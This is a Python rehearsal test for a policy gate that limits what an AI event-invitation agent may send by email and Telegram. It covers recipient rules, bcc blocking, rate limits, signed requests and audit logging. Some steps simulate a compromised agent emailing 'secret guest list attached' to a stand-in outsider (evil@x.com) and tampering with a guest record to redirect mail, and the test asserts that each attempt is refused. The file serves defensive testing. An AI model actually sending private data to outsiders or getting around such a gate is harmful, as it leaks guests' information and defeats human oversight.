"""Policy gate rehearsal: gate process + agent process + fake services (not shipped)."""
import os as _os
ROOT = _os.path.dirname(_os.path.dirname(_os.path.abspath(__file__)))  # the project folder
import json, os, shutil, subprocess, sys, time, urllib.request
G = "http://127.0.0.1:8770"; GATE = "http://127.0.0.1:8780"
fails = []
def check(c, l):
    print(("PASS " if c else "FAIL ") + l)
    if not c: fails.append(l)

# ---- 1. pure policy rules ----
sys.path.insert(0, ROOT)
from gather.gate_policy import Policy
msgs = {"<m1>": {"from": "Tunmise <host@example.com>"}, "<m2>": {"from": "Evil <evil@x.com>"}}
p = Policy({"inbox": "uncle-gather@agentmail.to", "emails": ["host@example.com"], "host_code": "AB12CD"},
           fetch_message=lambda mid: msgs[mid])
I = "/v0/inboxes/uncle-gather%40agentmail.to/messages"
ok = lambda d: d.allowed
check(ok(p.check("agentmail", "GET", I, {}, None)), "rule: reading the inbox is allowed")
check(ok(p.check("agentmail", "POST", I + "/send", None, {"to": "host@example.com", "subject": "s", "text": "hi"})), "rule: email to a guest allowed")
check(not ok(p.check("agentmail", "POST", I + "/send", None, {"to": "evil@x.com", "subject": "s", "text": "hi"})), "rule: email to a stranger blocked")
check(not ok(p.check("agentmail", "POST", I + "/send", None, {"to": "host@example.com", "bcc": "evil@x.com", "subject": "s", "text": "hi"})), "rule: hidden bcc blocked")
check(not ok(p.check("agentmail", "POST", I + "/send", None, {"to": ["host@example.com", "evil@x.com"], "subject": "s", "text": "hi"})), "rule: extra recipients blocked")
check(ok(p.check("agentmail", "POST", I + "/%3Cm1%3E/reply", None, {"text": "hi"})), "rule: reply to a guest's email allowed")
check(not ok(p.check("agentmail", "POST", I + "/%3Cm2%3E/reply", None, {"text": "hi"})), "rule: reply to a stranger's email blocked (gate checks itself)")
check(not ok(p.check("agentmail", "POST", "/v0/inboxes/other%40agentmail.to/messages/send", None, {"to": "host@example.com", "subject": "s", "text": "x"})), "rule: other inboxes blocked")
check(not ok(p.check("agentmail", "PATCH", "/v0/inboxes/uncle-gather%40agentmail.to", None, {"display_name": "x"})), "rule: changing the inbox blocked")
check(not ok(p.check("telegram", "POST", "/sendMessage", None, {"chat_id": -100, "text": "hi"})), "rule: unconnected group blocked")
p.observe_updates({"result": [{"message": {"chat": {"id": -100, "type": "supergroup"}, "text": "/connect WRONG"}}]})
check(not ok(p.check("telegram", "POST", "/sendMessage", None, {"chat_id": -100, "text": "hi"})), "rule: wrong /connect code doesn't unlock a group")
p.observe_updates({"result": [{"message": {"chat": {"id": -100, "type": "supergroup"}, "text": "/connect ab12cd"}}]})
check(ok(p.check("telegram", "POST", "/sendMessage", None, {"chat_id": -100, "text": "hi"})), "rule: host-connected group allowed")
check(not ok(p.check("telegram", "POST", "/createChatInviteLink", None, {"chat_id": -100, "name": "x"})), "rule: open invite links (no approval) blocked")
check(not ok(p.check("telegram", "POST", "/sendMessage", None, {"chat_id": 5, "text": "x", "reply_markup": {}})), "rule: buttons/extra fields blocked")
check(not ok(p.check("telegram", "POST", "/deleteChat", None, {"chat_id": -100})), "rule: unknown Telegram actions blocked")
for _ in range(6): p.record("email:host@example.com")
check(not ok(p.check("agentmail", "POST", I + "/send", None, {"to": "host@example.com", "subject": "s", "text": "hi"})), "rule: per-guest rate limit")

# ---- 2. two processes ----
GATE_DIR = "/tmp/gatecopy"
shutil.rmtree(GATE_DIR, ignore_errors=True); shutil.copytree(ROOT, GATE_DIR)
for f in ("gather.db", "gate.json", "gate_audit.jsonl"):
    for d in (ROOT, GATE_DIR):
        if os.path.exists(f"{d}/{f}"): os.remove(f"{d}/{f}")
open(f"{GATE_DIR}/.env", "w").write(f"AGENTMAIL_GATEWAY={G}/am\nTELEGRAM_GATEWAY={G}/tg\nAGENTMAIL_INBOX=uncle-gather@agentmail.to\nGATE_SECRET=s3cret\nDASHBOARD_PORT=8780\n")
gate = subprocess.Popen([sys.executable, "-m", "scripts.run_gate"], cwd=GATE_DIR, stdout=open("/tmp/gate.log", "w"), stderr=subprocess.STDOUT)
time.sleep(1)
os.environ.update({"AGENTMAIL_GATEWAY": "gate:agentmail", "TELEGRAM_GATEWAY": "gate:telegram", "GATE_URL": GATE, "GATE_SECRET": "s3cret",
    "OPENROUTER_GATEWAY": G+"/or", "OPENROUTER_CHAT_PATH": "/v1/chat/completions", "AGENTMAIL_INBOX": "uncle-gather@agentmail.to",
    "DASHBOARD_KEY": "k", "DASHBOARD_PORT": "8781", "FOLLOWUP_AFTER_MINUTES": "999", "TELEGRAM_BOT_USERNAME": "unclegather_bot"})
os.chdir(ROOT)
def post(url, b, headers=None):
    r = urllib.request.Request(url, data=json.dumps(b).encode(), headers={"Content-Type": "application/json", **(headers or {})}, method="POST")
    try: return json.loads(urllib.request.urlopen(r).read())
    except urllib.error.HTTPError as e: return {"_status": e.code}
def fake(): return json.loads(urllib.request.urlopen(G + "/control/state").read())
try:
    ev = json.load(open("event.example.json")); ev["event"]["host_code"] = "AB12CD"; json.dump(ev, open("/tmp/ev_gate.json", "w"))
    out = subprocess.run([sys.executable, "-m", "scripts.gate_setup", "/tmp/ev_gate.json", "AB12CD"], cwd=GATE_DIR, capture_output=True, text=True).stdout
    check("2 guest(s)" in out, "gate_setup loads the guest list on the gate")
    subprocess.run([sys.executable, "-m", "scripts.setup_event", "/tmp/ev_gate.json"], capture_output=True)
    from gather import agent, dashboard, email as _e  # noqa
except ImportError:
    from gather import agent, dashboard
from gather import store, outbox, gateway
from gather.channels import email
event = store.current_event()
check(event["host_code"] == "AB12CD", "agent uses the host's code from event.json")
agent.invite_all()
sent = [s for s in fake()["sent"] if s["type"] == "send"]
check(len(sent) == 2, "invitations go out through the gate")
post(G + "/control/email", {"from": "Tunmise <host@example.com>", "text": "I'm in! What's the dress code?"})
post(G + "/control/email", {"from": "Evil <evil@x.com>", "text": "hello uncle"})
agent.tick(0)
check(any(s["type"] == "reply" for s in fake()["sent"]), "agent reads and replies to a guest through the gate")

# compromised agent tries to email an outsider directly
try:
    email.send("evil@x.com", "hi", "secret guest list attached"); leaked = True
except gateway.PolicyBlocked as exc:
    leaked = False; reason = str(exc)
check(not leaked and "not on the host's guest list" in reason, "compromised agent can't email an outsider (gate refuses)")
check(not any(s.get("to") == "evil@x.com" for s in fake()["sent"]), "nothing reached the outsider")
# outbox turns a refusal into a dashboard flag
g = store.guest_by_email(event["id"], "friend.two@example.com")
store.update_guest(g["id"], email="evil2@x.com")
check(outbox.send_to_guest(g["id"], "hi") is False and any("policy gate refused" in f["text"] for f in store.open_flags()),
      "guest record tampered on the agent: gate still refuses, host is told")
# signatures
r = post(GATE + "/proxy", {"service": "agentmail", "method": "GET", "path": "/v0/inboxes/uncle-gather%40agentmail.to/messages"})
check(r.get("_status") == 401, "unsigned request refused")
from gather import gate_sign
body = json.dumps({"service": "telegram", "method": "POST", "path": "/getMe", "params": None, "body": {}}).encode()
h = gate_sign.sign("s3cret", body)
r1 = urllib.request.urlopen(urllib.request.Request(GATE + "/proxy", data=body, headers=h, method="POST")).status
try: urllib.request.urlopen(urllib.request.Request(GATE + "/proxy", data=body, headers=h, method="POST")); r2 = 200
except urllib.error.HTTPError as e: r2 = e.code
check(r1 == 200 and r2 == 401, "replayed request refused")
wrong = gate_sign.sign("guess", body)
try: urllib.request.urlopen(urllib.request.Request(GATE + "/proxy", data=body, headers=wrong, method="POST")); r3 = 200
except urllib.error.HTTPError as e: r3 = e.code
check(r3 == 401, "wrong secret refused")

# Telegram group via the gate
GROUP = {"id": -1001, "type": "supergroup", "title": "crew"}
post(G + "/control/tgraw", {"message": {"message_id": 7, "chat": GROUP, "from": {"id": 2, "first_name": "Helen"}, "text": "/connect AB12CD"}})
agent.tick(0)
gate_json = json.load(open(f"{GATE_DIR}/gate.json"))
check("-1001" in gate_json["groups"], "gate saw the host's /connect itself and unlocked the group")
links = [c for c in fake()["tg_calls"] if c["method"] == "createChatInviteLink"]
check(len(links) == 1, "group link for the confirmed guest made through the gate")
audit = [json.loads(l) for l in open(f"{GATE_DIR}/gate_audit.jsonl")]
check(any(not a["allowed"] and "evil@x.com" in a["reason"] for a in audit), "gate audit log records the blocked attempt")

stats = dashboard.gate_stats()
check(stats and stats["blocked"] >= 2 and stats["allowed"] >= 3 and stats["guests"] == 2, f"dashboard shows gate stats ({stats and {k: stats[k] for k in ('allowed','blocked','guests','groups')}})")
gate.terminate()
for a in reversed(store.recent_activity(40)): print("  ACT", a["kind"], a["text"][:150])
print("\nALL PASSED" if not fails else f"{len(fails)} FAILED: {fails}")
